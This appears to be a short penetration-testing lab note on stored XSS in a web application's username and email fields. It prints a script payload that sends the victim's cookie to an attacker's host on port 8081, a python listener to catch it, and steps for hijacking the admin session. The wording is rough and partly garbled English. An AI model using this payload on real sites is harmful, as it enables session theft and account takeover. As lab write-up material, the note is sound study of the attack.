---
description: >-
  XSS Session Cookie Stealing notes for web application penetration testing, exploitation workflow, payload validation, impact review, and remediation context.
icon: shield-halved
hidden: false
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS Session Cookie Stealing
## XSS
The application accepte the fields _username_ and _email_ without proper filtering. This allows the injection of scripts malicious.
<figure><img src="../../.gitbook/assets/{7E675F74-A87C-400F-8F48-032113ADFC7A}.png" alt=""><figcaption></figcaption></figure>
**Payload XSS**
We creates an user with the name below :
```javascript
<script>document.location='http://10.10.14.154:8081/?c='+document.cookie;</script>
```
**Réceptiwe of the cookie admin**
We listener on port 8081 :
```bash
python -m http.server 8081
```
<figure><img src="../../.gitbook/assets/{D2B4E367-F711-49BC-8357-6FCD46C36B45}.png" alt=""><figcaption></figcaption></figure>
Once the cookie captured, we obtain the session of the administrator :
<figure><img src="../../.gitbook/assets/image (2934).png" alt=""><figcaption></figcaption></figure>
We modify our cookie of session to the admin's one and access to the **administration console**.
<figure><img src="../../.gitbook/assets/image (2935).png" alt=""><figcaption></figcaption></figure>
